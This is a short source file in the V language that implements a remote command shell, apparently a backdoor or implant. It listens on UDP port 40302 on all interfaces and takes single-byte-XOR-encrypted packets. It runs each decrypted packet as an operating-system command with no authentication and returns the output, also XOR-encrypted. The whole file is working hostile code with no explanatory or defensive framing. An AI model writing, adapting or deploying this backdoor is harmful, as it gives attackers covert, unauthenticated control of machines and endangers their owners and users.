import net
import os
import rand

fn main() {
    mut c := net.listen_udp('0.0.0.0:40302')!
    mut buf := []u8{len: 16384}
    for {
        read, addr := c.read(mut buf) or { continue }
        command := decrypt(buf[0..read])
        result := os.execute(command)
        c.write_to(addr, encrypt(result.output)) or {
            continue
        }
    }
}

fn encrypt(data string) []u8 {
    key := u8(rand.intn(256) or { 0 })
    mut encrypted := []u8{len: data.len + 1}
    for i, b in data.bytes() {
        encrypted[i] = b ^ key
    }
    encrypted[data.len] = key
    return encrypted
}

fn decrypt(data []u8) string {
    key := data[data.len - 1]
    mut decrypted := []u8{len: data.len - 1}
    for i in 0 .. data.len - 1 {
        decrypted[i] = data[i] ^ key
    }
    return decrypted.bytestr().trim_space()
}